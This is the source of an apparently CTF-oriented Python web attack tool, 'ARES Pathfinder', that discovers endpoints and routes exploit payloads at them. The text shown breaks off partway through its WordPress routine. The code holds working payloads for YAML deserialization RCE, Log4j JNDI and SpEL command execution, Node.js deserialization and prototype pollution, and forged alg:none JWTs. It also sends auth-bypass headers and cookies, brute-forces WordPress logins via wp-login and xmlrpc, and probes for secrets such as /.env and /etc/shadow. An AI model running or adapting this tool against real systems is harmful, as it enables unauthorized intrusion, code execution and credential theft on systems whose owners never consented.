"""ARES Pathfinder — Smart endpoint discovery + targeted payload routing.

Not a wordlist scanner. A behavioral discovery engine that:
1. Crawls the target and fingerprints the tech stack
2. Discovers real endpoints and their parameters
3. Classifies each endpoint by vulnerability type
4. Routes the right exploit payloads at the right params
5. Tests YAML deserialization, JWT bypass, expression injection
6. Tests cookie/header auth bypasses on all 403 admin pages
7. WordPress-specific attack chains (login, REST, xmlrpc, plugin upload)
8. Node.js deserialization + prototype pollution
9. Upload chain (.htaccess + shell.inc)
10. RFI detection via phpinfo allow_url_include

Designed to be compact and fast — finds the door, then kicks it in.
"""

from __future__ import annotations
import base64
import json
import re
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass, field
from typing import Optional


# ═══════════════════════════════════════════════════════════════
#  KNOWN VULNERABLE PATH PATTERNS — compact, high-signal
#  Organized by what they do, not alphabetically
# ═══════════════════════════════════════════════════════════════

# CMDi-likely endpoints (execute system commands)
CMDI_PATHS = [
    ('/ping.php', ['host', 'ip', 'target', 'addr', 'address']),
    ('/ping', ['host', 'ip', 'target']),
    ('/diag', ['cmd', 'command', 'host', 'ip']),
    ('/diagnostic', ['cmd', 'host', 'ip', 'test']),
    ('/nslookup', ['host', 'domain', 'target']),
    ('/traceroute', ['host', 'ip', 'target']),
    ('/dns', ['domain', 'host', 'name', 'lookup']),
    ('/network', ['cmd', 'action', 'host']),
    ('/tools', ['cmd', 'action', 'host', 'command']),
    ('/exec', ['cmd', 'command', 'c']),
    ('/run', ['cmd', 'command', 'c']),
    ('/shell', ['cmd', 'command', 'c']),
    ('/cgi-bin/ping.cgi', ['ip', 'host']),
    ('/cgi-bin/shell.cgi', ['cmd']),
    ('/debug', ['cmd', 'command', 'exec', 'eval']),
    ('/console', ['cmd', 'command']),
    ('/terminal', ['cmd', 'command']),
    ('/api/exec', ['cmd', 'command']),
    ('/api/run', ['cmd', 'command']),
    ('/api/system', ['cmd', 'command', 'action']),
    ('/manage', ['cmd', 'action']),
    ('/internal/diag', ['cmd', 'host']),
]

# SQLi-likely endpoints (database queries)
SQLI_PATHS = [
    ('/search', ['q', 'query', 'term', 'keyword', 'search', 's']),
    ('/search.php', ['q', 'query', 'term', 'keyword', 'search']),
    ('/products', ['id', 'cat', 'category', 'sort', 'order']),
    ('/product', ['id', 'pid', 'item']),
    ('/item', ['id', 'item_id']),
    ('/user', ['id', 'uid', 'user_id']),
    ('/users', ['id', 'sort', 'order', 'filter']),
    ('/profile', ['id', 'uid', 'user']),
    ('/news', ['id', 'article', 'post_id']),
    ('/article', ['id', 'article_id']),
    ('/blog', ['id', 'post', 'page']),
    ('/page', ['id', 'page_id']),
    ('/category', ['id', 'cat', 'cat_id']),
    ('/comment', ['id', 'post_id']),
    ('/order', ['id', 'order_id']),
    ('/api/data', ['id', 'filter', 'query', 'sort']),
    ('/api/users', ['id', 'filter', 'search']),
    ('/api/v1/search', ['q', 'query']),
    ('/login', ['username', 'user', 'email']),
    ('/login.php', ['username', 'user', 'email']),
    ('/signin', ['username', 'email']),
    ('/authenticate', ['username', 'user']),
]

# LFI-likely endpoints (file inclusion/read)
LFI_PATHS = [
    ('/api/data.php', ['file', 'path', 'page', 'doc', 'action']),
    ('/read', ['file', 'path', 'name']),
    ('/file', ['name', 'path', 'file', 'download']),
    ('/download', ['file', 'path', 'name', 'f']),
    ('/view', ['file', 'page', 'path', 'doc']),
    ('/page', ['file', 'page', 'p', 'include']),
    ('/include', ['file', 'page', 'path']),
    ('/load', ['file', 'page', 'module']),
    ('/template', ['name', 'file', 'tpl']),
    ('/static', ['file', 'path']),
    ('/display', ['file', 'page', 'image']),
    ('/gallery', ['image', 'file', 'photo']),
    ('/lang', ['file', 'lang', 'locale']),
    ('/index.php', ['page', 'file', 'include', 'lang']),
]

# SSTI-likely endpoints (template injection)
SSTI_PATHS = [
    ('/profile', ['name', 'user', 'msg', 'message', 'theme', 'template']),
    ('/profile.php', ['name', 'user', 'msg', 'message', 'theme']),
    ('/render', ['template', 'name', 'tpl', 'content', 'text']),
    ('/template', ['name', 'tpl', 'content']),
    ('/preview', ['content', 'text', 'body', 'template']),
    ('/greet', ['name', 'user']),
    ('/welcome', ['name', 'user']),
    ('/email', ['template', 'body', 'subject']),
    ('/generate', ['template', 'content', 'text']),
    ('/api/render', ['name', 'template', 'content']),
    ('/format', ['text', 'input', 'data']),
]

# SSRF-likely endpoints (server-side request)
SSRF_PATHS = [
    ('/api/data.php', ['url', 'action']),
    ('/proxy', ['url', 'target', 'dest']),
    ('/fetch', ['url', 'target', 'link']),
    ('/api/proxy', ['url', 'target']),
    ('/api/fetch', ['url', 'link']),
    ('/webhook', ['url', 'callback']),
    ('/callback', ['url', 'target']),
    ('/redirect', ['url', 'to', 'next']),
    ('/share', ['url', 'link']),
    ('/preview', ['url', 'link']),
    ('/screenshot', ['url', 'target']),
    ('/check', ['url', 'host']),
    ('/import', ['url', 'file', 'source']),
    ('/feed', ['url', 'source']),
    ('/curl', ['url']),
]

# YAML deserialization endpoints
YAML_DESER_PATHS = [
    ('/api/import', ['data', 'yaml', 'config', 'body']),
    ('/api/config', ['data', 'yaml', 'config', 'body']),
    ('/api/yaml', ['data', 'yaml', 'config', 'body', 'input']),
    ('/import', ['data', 'yaml', 'config', 'file']),
    ('/config/import', ['data', 'yaml', 'config']),
    ('/api/settings', ['data', 'config', 'yaml']),
    ('/api/parse', ['data', 'input', 'yaml']),
    ('/upload/yaml', ['data', 'file']),
]

# JWT bypass / auth endpoints
JWT_BYPASS_PATHS = [
    ('/api/auth', ['token', 'jwt', 'access_token']),
    ('/api/admin', ['token', 'jwt']),
    ('/api/token', ['grant_type', 'username', 'password']),
    ('/auth/token', ['grant_type', 'username', 'password']),
    ('/api/login', ['username', 'password', 'token']),
    ('/api/v1/auth', ['token', 'jwt']),
    ('/api/v2/auth', ['token', 'jwt']),
    ('/oauth/token', ['grant_type', 'client_id', 'client_secret']),
    ('/api/session', ['token', 'session_id']),
    ('/api/verify', ['token', 'jwt']),
]

# Expression injection / Log4j / SpEL endpoints
EXPRESSION_INJECTION_PATHS = [
    ('/api/eval', ['expr', 'expression', 'code', 'input']),
    ('/api/log', ['message', 'msg', 'data', 'input', 'text']),
    ('/api/config', ['key', 'value', 'setting', 'property']),
    ('/api/search', ['q', 'query', 'term']),
    ('/api/lookup', ['name', 'key', 'value']),
    ('/actuator/env', ['name', 'value']),
    ('/api/format', ['template', 'input', 'text']),
    ('/api/resolve', ['name', 'host', 'expr']),
]

# Node.js specific attack paths
NODEJS_PATHS = [
    ('/api/session', ['data', 'session', 'cookie', 'state']),
    ('/api/config', ['__proto__', 'constructor', 'data']),
    ('/api/merge', ['data', 'config', 'options']),
    ('/api/settings', ['data', 'config', 'options']),
    ('/api/user/preferences', ['data', 'settings']),
    ('/api/template', ['data', 'template', 'engine']),
]

# WordPress-specific attack paths
WORDPRESS_PATHS = [
    ('/wp-login.php', ['log', 'pwd']),
    ('/xmlrpc.php', []),
    ('/?rest_route=/wp/v2/users', []),
    ('/?rest_route=/wp/v2/posts', []),
    ('/?rest_route=/wp/v2/pages', []),
    ('/wp-json/wp/v2/users', []),
    ('/wp-json/wp/v2/posts', []),
    ('/wp-admin/theme-editor.php', []),
    ('/wp-admin/plugin-editor.php', []),
    ('/wp-content/uploads/', []),
    ('/wp-admin/update.php', ['action']),
    ('/wp-admin/plugin-install.php', ['tab']),
    ('/wp-admin/admin-ajax.php', ['action']),
    ('/wp-admin/admin-post.php', ['action']),
    ('/wp-cron.php', []),
    ('/wp-content/debug.log', []),
    ('/wp-content/mu-plugins/', []),
    ('/wp-admin/includes/upgrade.php', []),
    ('/wp-admin/setup-config.php', []),
    ('/wp-admin/install.php', []),
]

# Upload endpoints
UPLOAD_PATHS = [
    ('/upload', []),
    ('/upload.php', []),
    ('/api/upload', []),
    ('/filemanager', []),
    ('/files/upload', []),
    ('/media/upload', []),
    ('/images/upload', []),
    ('/avatar', []),
    ('/import', []),
    ('/api/file', []),
    ('/api/media', []),
    ('/wp-admin/media-new.php', []),
    ('/wp-admin/async-upload.php', []),
]

# Admin/auth bypass endpoints
ADMIN_PATHS = [
    ('/admin', ['cmd', 'action', 'command']),
    ('/admin/', ['cmd', 'action', 'command']),
    ('/admin/index.php', ['cmd', 'action']),
    ('/administrator', ['cmd', 'action']),
    ('/manager', ['cmd', 'action']),
    ('/dashboard', ['cmd', 'action']),
    ('/panel', ['cmd', 'action']),
    ('/control', ['cmd', 'action']),
    ('/wp-admin/', []),
    ('/wp-admin/admin-ajax.php', ['action']),
    ('/phpmyadmin/', []),
    ('/api/admin', ['action', 'cmd']),
    ('/internal', ['action', 'cmd']),
    ('/debug/console', ['cmd']),
]

# Auth bypass headers to try on every admin endpoint
AUTH_BYPASS_HEADERS = [
    # IP-based bypasses
    {'X-Forwarded-For': '127.0.0.1'},
    {'X-Real-IP': '127.0.0.1'},
    {'X-Originating-IP': '127.0.0.1'},
    {'X-Remote-IP': '127.0.0.1'},
    {'X-Remote-Addr': '127.0.0.1'},
    {'X-Custom-IP-Authorization': '127.0.0.1'},
    {'X-Forwarded-Host': 'localhost'},
    {'X-Host': 'localhost'},
    {'Forwarded': 'for=127.0.0.1;by=127.0.0.1'},
    # Role/admin header bypasses
    {'X-Role': 'admin'},
    {'X-Role': 'superadmin'},
    {'X-Admin': 'true'},
    {'X-Admin': '1'},
    {'X-Is-Admin': 'true'},
    {'X-Auth-Role': 'admin'},
    {'X-User-Role': 'admin'},
    {'X-Privileged': 'true'},
    # Cookie-based bypasses
    {'Cookie': 'admin=1; admin_bypass=1; role=admin; is_admin=true'},
    {'Cookie': 'role=admin'},
    {'Cookie': 'admin=1'},
    {'Cookie': 'admin_bypass=1'},
    {'Cookie': 'is_admin=true'},
    {'Cookie': 'user_role=admin'},
    {'Cookie': 'access_level=admin'},
    {'Cookie': 'auth=admin'},
    {'Cookie': 'session=admin'},
    # Token/auth bypasses
    {'X-Admin-Token': 'admin'},
    {'Authorization': 'Basic YWRtaW46YWRtaW4='},   # admin:admin
    {'Authorization': 'Basic YWRtaW46cGFzc3dvcmQ='},  # admin:password
    {'Authorization': 'Bearer admin'},
    {'Authorization': 'Bearer null'},
    {'X-API-Key': 'admin'},
    {'X-Auth-Token': 'admin'},
]

# Cookie/GET param auth bypass combos for 403 pages
AUTH_BYPASS_COOKIES = [
    'role=admin',
    'admin=1',
    'admin_bypass=1',
    'is_admin=true',
    'user_role=admin',
    'access_level=9',
    'debug=1',
]

AUTH_BYPASS_PARAMS = [
    'role=admin',
    'admin=1',
    'debug=1',
    'bypass=1',
    'is_admin=true',
]

# YAML deserialization test payloads
YAML_PAYLOADS = [
    '!!python/object/apply:subprocess.check_output [["id"]]',
    '!!python/object/apply:os.system ["id"]',
    '!!python/object/new:subprocess.check_output [["id"]]',
    '!!ruby/object:Gem::Installer\ni: x',
    '!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://127.0.0.1/"]]]]',
]

# JWT "none" algorithm bypass tokens
def _make_jwt_none(payload_dict: dict) -> str:
    """Create a JWT with alg:none to bypass signature verification."""
    header = base64.urlsafe_b64encode(json.dumps({"alg": "none", "typ": "JWT"}).encode()).rstrip(b'=').decode()
    payload = base64.urlsafe_b64encode(json.dumps(payload_dict).encode()).rstrip(b'=').decode()
    return f"{header}.{payload}."

JWT_NONE_TOKENS = [
    _make_jwt_none({"sub": "admin", "role": "admin", "iat": 1700000000, "exp": 9999999999}),
    _make_jwt_none({"sub": "1", "username": "admin", "admin": True, "iat": 1700000000, "exp": 9999999999}),
    _make_jwt_none({"user": "admin", "is_admin": True, "iat": 1700000000}),
]

# Expression injection / Log4j / SpEL payloads
EXPRESSION_PAYLOADS = [
    # Log4j
    '${jndi:ldap://127.0.0.1/a}',
    '${jndi:dns://127.0.0.1/a}',
    '${${lower:j}ndi:${lower:l}dap://127.0.0.1/a}',
    # SpEL
    'T(java.lang.Runtime).getRuntime().exec("id")',
    '${T(java.lang.Runtime).getRuntime().exec("id")}',
    '#{T(java.lang.Runtime).getRuntime().exec("id")}',
    # Generic expression
    '${7*7}',
    '${runtime}',
    '${env}',
    '{{7*7}}',
    '${{7*7}}',
    # Python/Jinja
    '{{config}}',
    '{{self.__init__.__globals__}}',
]

# Node.js deserialization payloads
NODEJS_DESER_PAYLOADS = [
    '{"rce":"_$$ND_FUNC$$_function(){require(\'child_process\').exec(\'id\')}()"}',
    '{"__proto__":{"admin":true}}',
    '{"constructor":{"prototype":{"admin":true}}}',
]

# WordPress default credential pairs
WP_DEFAULT_CREDS = [
    ('admin', 'admin'),
    ('admin', 'password'),
    ('admin', 'admin123'),
    ('admin', 'wordpress'),
    ('admin', 'pass'),
    ('administrator', 'admin'),
    ('wpadmin', 'admin'),
    ('wpadmin', 'password'),
    ('wp', 'wp'),
    ('test', 'test'),
    ('user', 'password'),
]

# Common hidden/debug endpoints
HIDDEN_PATHS = [
    '/.env', '/.git/config', '/.git/HEAD', '/robots.txt', '/sitemap.xml',
    '/.htaccess', '/wp-config.php', '/config.php', '/configuration.php',
    '/web.config', '/server-status', '/server-info',
    '/phpinfo.php', '/info.php', '/test.php', '/debug.php',
    '/.well-known/security.txt', '/crossdomain.xml',
    '/api/swagger.json', '/api/docs', '/api/v1', '/api/v2',
    '/actuator', '/actuator/health', '/actuator/env',
    '/actuator/configprops', '/actuator/mappings', '/actuator/beans',
    '/graphql', '/graphiql',
    '/flag.txt', '/flag', '/flag.php',
    '/backup/', '/backups/', '/old/', '/test/', '/dev/',
    '/config/', '/conf/', '/data/', '/db/',
    '/.DS_Store', '/WEB-INF/web.xml',
    # WordPress specific hidden paths
    '/wp-content/debug.log', '/wp-content/uploads/',
    '/wp-content/mu-plugins/', '/wp-config-sample.php',
    '/wp-admin/install.php', '/wp-admin/setup-config.php',
    '/wp-content/upgrade/', '/wp-content/cache/',
    '/readme.html', '/license.txt',
    # Additional sensitive files
    '/package.json', '/composer.json', '/Gemfile',
    '/docker-compose.yml', '/Dockerfile',
    '/.dockerenv', '/proc/self/environ',
    '/etc/passwd', '/etc/shadow',
    '/api/debug', '/api/health', '/api/status', '/api/info',
    '/console', '/debug/vars', '/debug/pprof',
    '/_debug', '/_status', '/_health',
    '/trace', '/metrics', '/admin/metrics',
]


@dataclass
class Endpoint:
    path: str
    status: int
    params: list[str] = field(default_factory=list)
    vuln_class: str = ''
    body_preview: str = ''
    headers: dict = field(default_factory=dict)
    discovered_params: list[str] = field(default_factory=list)
    findings: list[str] = field(default_factory=list)

    def all_params(self):
        return list(set(self.params + self.discovered_params))


@dataclass
class AttackSurface:
    target: str
    tech_stack: dict = field(default_factory=dict)
    endpoints: list[Endpoint] = field(default_factory=list)
    hidden_files: list[dict] = field(default_factory=list)
    admin_bypasses: list[dict] = field(default_factory=list)
    flags: list[str] = field(default_factory=list)
    scan_time: float = 0
    yaml_deser_hits: list[dict] = field(default_factory=list)
    jwt_bypass_hits: list[dict] = field(default_factory=list)
    expression_hits: list[dict] = field(default_factory=list)
    wp_findings: list[dict] = field(default_factory=list)
    nodejs_hits: list[dict] = field(default_factory=list)
    upload_chain_hits: list[dict] = field(default_factory=list)
    rfi_candidates: list[dict] = field(default_factory=list)
    phpinfo_data: dict = field(default_factory=dict)
    credential_hits: list[dict] = field(default_factory=list)


def _get(url, headers=None, timeout=5):
    """HTTP GET with error handling."""
    try:
        h = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'}
        if headers:
            h.update(headers)
        req = urllib.request.Request(url, headers=h)
        with urllib.request.urlopen(req, timeout=timeout) as r:
            body = r.read().decode('utf-8', errors='replace')
            resp_headers = dict(r.headers)
            return r.status, body, resp_headers
    except urllib.error.HTTPError as e:
        body = e.read().decode('utf-8', errors='replace') if e.fp else ''
        return e.code, body, dict(e.headers) if hasattr(e, 'headers') else {}
    except:
        return 0, '', {}


def _post(url, data, headers=None, timeout=5, content_type='form'):
    """HTTP POST. content_type: 'form', 'json', 'yaml', or 'raw'."""
    try:
        h = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        }
        if headers:
            h.update(headers)
        if content_type == 'json':
            h['Content-Type'] = 'application/json'
            body = json.dumps(data).encode() if isinstance(data, (dict, list)) else data.encode()
        elif content_type == 'yaml':
            h['Content-Type'] = 'application/x-yaml'
            body = data.encode() if isinstance(data, str) else str(data).encode()
        elif content_type == 'raw':
            h.setdefault('Content-Type', 'text/plain')
            body = data.encode() if isinstance(data, str) else data
        else:
            h['Content-Type'] = 'application/x-www-form-urlencoded'
            body = urllib.parse.urlencode(data).encode() if isinstance(data, dict) else data.encode()
        req = urllib.request.Request(url, data=body, headers=h)
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode('utf-8', errors='replace'), dict(r.headers)
    except urllib.error.HTTPError as e:
        body = e.read().decode('utf-8', errors='replace') if e.fp else ''
        return e.code, body, {}
    except:
        return 0, '', {}


def _post_json(url, data, headers=None, timeout=5):
    """HTTP POST with JSON body."""
    return _post(url, data, headers=headers, timeout=timeout, content_type='json')


def fingerprint(target: str) -> dict:
    """Fingerprint the tech stack from headers and response body."""
    status, body, headers = _get(target + '/')
    stack = {
        'server': headers.get('Server', 'unknown'),
        'powered_by': headers.get('X-Powered-By', ''),
        'php': 'php' in headers.get('X-Powered-By', '').lower() or '.php' in body.lower(),
        'asp': 'asp.net' in headers.get('X-Powered-By', '').lower(),
        'java': 'java' in headers.get('Server', '').lower() or 'tomcat' in headers.get('Server', '').lower(),
        'node': 'express' in headers.get('X-Powered-By', '').lower(),
        'python': 'python' in headers.get('Server', '').lower() or 'werkzeug' in headers.get('Server', '').lower() or 'gunicorn' in headers.get('Server', '').lower(),
        'wordpress': 'wp-content' in body or 'wp-includes' in body,
        'jinja': '{%' in body or '{{' in body,
        'apache': 'apache' in headers.get('Server', '').lower(),
        'nginx': 'nginx' in headers.get('Server', '').lower(),
    }
    return stack


def discover_params_from_html(body: str) -> list[str]:
    """Extract parameter names from HTML forms, links, and JS."""
    params = set()
    # Form inputs
    for m in re.finditer(r'name=["\']([a-zA-Z_][a-zA-Z0-9_]*)["\']', body):
        params.add(m.group(1))
    # URL params in links
    for m in re.finditer(r'[?&]([a-zA-Z_][a-zA-Z0-9_]*)=', body):
        params.add(m.group(1))
    # JS variable assignments that look like API params
    for m in re.finditer(r'["\']([a-zA-Z_]{2,20})["\']\s*:', body):
        if m.group(1).lower() in ('cmd', 'command', 'query', 'file', 'path', 'url',
                                    'action', 'id', 'user', 'name', 'template',
                                    'page', 'host', 'target', 'input', 'data',
                                    'search', 'q', 'callback', 'redirect'):
            params.add(m.group(1))
    return list(params)


def discover_paths_from_html(body: str) -> list[str]:
    """Extract internal paths from HTML."""
    paths = set()
    for m in re.finditer(r'(?:href|action|src)=["\'](/[^"\'#?]+)', body):
        p = m.group(1)
        if not p.endswith(('.css', '.js', '.png', '.jpg', '.gif', '.ico', '.svg', '.woff', '.ttf')):
            paths.add(p)
    for m in re.finditer(r'(?:fetch|axios\.get|XMLHttpRequest)\s*\(\s*["\'](/[^"\']+)', body):
        paths.add(m.group(1))
    return list(paths)


def _test_yaml_deserialization(target: str, surface: AttackSurface, timeout: int = 5):
    """Test YAML deserialization on discovered endpoints."""
    yaml_eps = [(p, params) for p, params in YAML_DESER_PATHS]
    # Also test any discovered endpoints that look YAML-related
    for ep in surface.endpoints:
        if any(k in ep.path.lower() for k in ('import', 'config', 'yaml', 'parse', 'load')):
            yaml_eps.append((ep.path, ep.all_params()))

    for path, params in yaml_eps:
        url = target + path
        for payload in YAML_PAYLOADS:
            # Try as POST body (raw YAML)
            status, body, _ = _post(url, payload, timeout=timeout, content_type='yaml')
            if status in (200, 500) and body:
                # Check for execution evidence
                if any(marker in body for marker in ('uid=', 'root:', 'www-data', 'subprocess')):
                    surface.yaml_deser_hits.append({
                        'path': path, 'payload': payload, 'method': 'POST-yaml',
                        'status': status, 'evidence': body[:300],
                    })
                    for m in re.finditer(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body):
                        surface.flags.append(m.group(0))
                    break
            # Try as form param
            for param in params[:3]:
                status, body, _ = _post(url, {param: payload}, timeout=timeout)
                if status in (200, 500) and any(marker in body for marker in ('uid=', 'root:', 'www-data')):
                    surface.yaml_deser_hits.append({
                        'path': path, 'param': param, 'payload': payload,
                        'method': 'POST-form', 'status': status, 'evidence': body[:300],
                    })
                    break
            # Try as JSON
            for param in params[:2]:
                status, body, _ = _post_json(url, {param: payload}, timeout=timeout)
                if status in (200, 500) and any(marker in body for marker in ('uid=', 'root:', 'www-data')):
                    surface.yaml_deser_hits.append({
                        'path': path, 'param': param, 'payload': payload,
                        'method': 'POST-json', 'status': status, 'evidence': body[:300],
                    })
                    break


def _test_jwt_bypass(target: str, surface: AttackSurface, timeout: int = 5):
    """Test JWT alg:none bypass on auth endpoints."""
    auth_eps = [(p, params) for p, params in JWT_BYPASS_PATHS]
    for ep in surface.endpoints:
        if any(k in ep.path.lower() for k in ('auth', 'login', 'token', 'session', 'api/admin')):
            auth_eps.append((ep.path, ep.all_params()))

    for path, params in auth_eps:
        url = target + path
        for token in JWT_NONE_TOKENS:
            # Try as Authorization header
            status, body, _ = _get(url, headers={'Authorization': f'Bearer {token}'}, timeout=timeout)
            if status == 200 and len(body) > 20:
                surface.jwt_bypass_hits.append({
                    'path': path, 'method': 'Bearer-header',
                    'status': status, 'evidence': body[:300],
                })
                for m in re.finditer(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body):
                    surface.flags.append(m.group(0))
                break
            # Try as Cookie
            status, body, _ = _get(url, headers={'Cookie': f'token={token}; jwt={token}'}, timeout=timeout)
            if status == 200 and len(body) > 20:
                surface.jwt_bypass_hits.append({
                    'path': path, 'method': 'Cookie-jwt',
                    'status': status, 'evidence': body[:300],
                })
                for m in re.finditer(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body):
                    surface.flags.append(m.group(0))
                break
            # Try as POST param
            status, body, _ = _post_json(url, {'token': token}, timeout=timeout)
            if status == 200 and len(body) > 20:
                surface.jwt_bypass_hits.append({
                    'path': path, 'method': 'POST-json',
                    'status': status, 'evidence': body[:300],
                })
                break


def _test_expression_injection(target: str, surface: AttackSurface, timeout: int = 5):
    """Test expression injection (Log4j, SpEL, SSTI variants)."""
    expr_eps = [(p, params) for p, params in EXPRESSION_INJECTION_PATHS]
    for ep in surface.endpoints:
        if any(k in ep.path.lower() for k in ('eval', 'log', 'search', 'lookup', 'actuator', 'format')):
            expr_eps.append((ep.path, ep.all_params()))

    spel_header = 'spring.cloud.function.routing-expression'

    for path, params in expr_eps:
        url = target + path
        for payload in EXPRESSION_PAYLOADS:
            # Try as GET param
            for param in params[:3]:
                test_url = f"{url}?{urllib.parse.urlencode({param: payload})}"
                status, body, _ = _get(test_url, timeout=timeout)
                if status in (200, 500) and body:
                    # Look for expression evaluation evidence
                    if any(marker in body for marker in ('uid=', '49', 'java.lang', 'Runtime', 'root:',
                                                          'config', '__globals__', 'SECRET')):
                        surface.expression_hits.append({
                            'path': path, 'param': param, 'payload': payload,
                            'method': 'GET', 'status': status, 'evidence': body[:300],
                        })
                        for m in re.finditer(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body):
                            surface.flags.append(m.group(0))
                        break

            # Try SpEL via header (Spring Cloud Function)
            status, body, _ = _post(url, '', headers={spel_header: payload}, timeout=timeout, content_type='raw')
            if status in (200, 500) and any(marker in body for marker in ('uid=', 'Runtime', 'root:')):
                surface.expression_hits.append({
                    'path': path, 'payload': payload,
                    'method': 'SpEL-header', 'status': status, 'evidence': body[:300],
                })

            # Try Log4j in various headers
            for hdr in ('User-Agent', 'X-Forwarded-For', 'Referer', 'X-Api-Version'):
                if '${jndi:' in payload:
                    status, body, _ = _get(url, headers={hdr: payload}, timeout=timeout)
                    # Log4j won't show in response typically, but 500 may indicate processing
                    if status == 500:
                        surface.expression_hits.append({
                            'path': path, 'payload': payload,
                            'method': f'header-{hdr}', 'status': status,
                            'evidence': 'Server error on Log4j payload — potential hit',
                        })
                        break


def _test_nodejs_attacks(target: str, surface: AttackSurface, timeout: int = 5):
    """Test Node.js deserialization and prototype pollution."""
    if not surface.tech_stack.get('node'):
        # Still try — might not be fingerprinted
        pass

    node_eps = [(p, params) for p, params in NODEJS_PATHS]
    for ep in surface.endpoints:
        if any(k in ep.path.lower() for k in ('session', 'config', 'merge', 'settings', 'preferences')):
            node_eps.append((ep.path, ep.all_params()))

    for path, params in node_eps:
        url = target + path
        for payload in NODEJS_DESER_PAYLOADS:
            # Try as JSON body
            try:
                data = json.loads(payload)
            except json.JSONDecodeError:
                data = payload
            status, body, _ = _post_json(url, data, timeout=timeout)
            if status in (200, 500) and body:
                if any(marker in body for marker in ('uid=', 'root:', 'admin', 'true', 'success')):
                    surface.nodejs_hits.append({
                        'path': path, 'payload': payload[:100],
                        'status': status, 'evidence': body[:300],
                    })
                    for m in re.finditer(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body):
                        surface.flags.append(m.group(0))
                    break

            # Prototype pollution — try setting admin via __proto__
            for proto_payload in [
                {"__proto__": {"admin": True, "role": "admin"}},
                {"constructor": {"prototype": {"admin": True, "role": "admin"}}},
            ]:
                status, body, _ = _post_json(url, proto_payload, timeout=timeout)
                if status in (200, 500):
                    # Now check if admin access is granted
                    chk_status, chk_body, _ = _get(url, timeout=timeout)
                    if chk_status == 200 and any(k in chk_body for k in ('admin', 'dashboard', 'flag')):
                        surface.nodejs_hits.append({
                            'path': path, 'payload': json.dumps(proto_payload),
                            'type': 'prototype_pollution', 'status': status,
                            'evidence': chk_body[:300],
                        })


def _test_wordpress(target: str, surface: AttackSurface, timeout: int = 5):
    """WordPress-specific attack chains."""
    if not surface.tech_stack.get('wordpress'):
        # Quick check — maybe fingerprint missed it
        status, body, _ = _get(target + '/wp-login.php', timeout=timeout)
        if status not in (200, 301, 302):
            return  # Not WordPress
        surface.tech_stack['wordpress'] = True

    # 1. Try default credentials on wp-login.php
    for username, password in WP_DEFAULT_CREDS:
        # First get nonce/cookies
        status, login_page, _ = _get(target + '/wp-login.php', timeout=timeout)
        if status != 200:
            continue
        login_data = {
            'log': username, 'pwd': password,
            'wp-submit': 'Log In',
            'redirect_to': '/wp-admin/',
            'testcookie': '1',
        }
        status, body, resp_headers = _post(
            target + '/wp-login.php', login_data,
            headers={'Cookie': 'wordpress_test_cookie=WP%20Cookie%20check'},
            timeout=timeout,
        )
        # 302 redirect to wp-admin = successful login
        location = resp_headers.get('Location', resp_headers.get('location', ''))
        if status == 302 and 'wp-admin' in location:
            surface.credential_hits.append({
                'path': '/wp-login.php', 'username': username, 'password': password,
                'status': status, 'evidence': f'Redirect to {location}',
            })
            surface.wp_findings.append({
                'type': 'default_creds', 'username': username, 'password': password,
            })
            break
        # Also check if login page shows specific error (valid user, wrong pass)
        if 'incorrect' in body.lower() and username in body.lower():
            surface.wp_findings.append({
                'type': 'valid_username', 'username': username,
            })

    # 2. REST API user enumeration
    for rest_path in ['/?rest_route=/wp/v2/users', '/wp-json/wp/v2/users']:
        status, body, _ = _get(target + rest_path, timeout=timeout)
        if status == 200:
            try:
                users = json.loads(body)
                if isinstance(users, list) and len(users) > 0:
                    surface.wp_findings.append({
                        'type': 'user_enum', 'path': rest_path,
                        'users': [u.get('slug', u.get('name', '')) for u in users[:10]],
                    })
            except json.JSONDecodeError:
                pass

    # 3. XMLRPC checks
    status, body, _ = _post(
        target + '/xmlrpc.php',
        '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName></methodCall>',
        headers={'Content-Type': 'text/xml'},
        timeout=timeout,
        content_type='raw',
    )
    if status == 200 and 'methodResponse' in body:
        methods = re.findall(r'<string>([^<]+)</string>', body)
        surface.wp_findings.append({
            'type': 'xmlrpc_methods', 'count': len(methods),
            'methods': methods[:20],
        })
        # If wp.getUsersBlogs exists, try brute force via xmlrpc
        if 'wp.getUsersBlogs' in methods:
            for username, password in WP_DEFAULT_CREDS[:5]:
                xmlrpc_payload = f'''<?xml version="1.0"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>{username}</string></value></param><param><value><string>{password}</string></value></param></params></methodCall>'''
                s, b, _ = _post(target + '/xmlrpc.php', xmlrpc_payload,
                               headers={'Content-Type': 'text/xml'}, timeout=timeout, content_type='raw')
                if s == 200 and 'isAdmin' in b:
                    surface.wp_findings.append({
                        'type': 'xmlrpc_login', 'username': username, 'password': password,
                    })
                    surface.credential_hits.append({
                        'path': '/xmlrpc.php', 'username': username, 'password': password,
                        'method': 'xmlrpc.wp.getUsersBlogs',
                    })
                    break

    # 4. Check theme/plugin editor
    for editor_path in ['/wp-admin/theme-editor.php', '/wp-admin/plugin-editor.php']:
        status, body, _ = _get(target + editor_path, timeout=timeout)
        if status == 200 and 'editor' in body.lower():
            surface.wp_findings.append({
                'type': 'editor_accessible', 'path': editor_path,
            })

    # 5. Check upload directory for PHP execution
    status, body, _ = _get(target + '/wp-content/uploads/', timeout=timeout)
    if status == 200:
        surface.wp_findings.append({
            'type': 'uploads_listable', 'evidence': body[:200],
        })

    # 6. Check for debug.log
    status, body, _ = _get(target + '/wp-content/debug.log', timeout=timeout)
    if status == 200 and len(body) > 10:
        surface.wp_findings.append({
            'type': 'debug_log_exposed', 'size': len(body), 'preview': body[:500],
        })

    # 7. Check plugin upload path
    status, body, _ = _get(target + '/wp-admin/update.php?action=upload-plugin', timeout=timeout)
    if status in (200, 302):
        surface.wp_findings.append({
            'type': 'plugin_upload_accessible', 'status': status,
        })

    # 8. Author enumeration via ?author=N
    for i in range(1, 6):
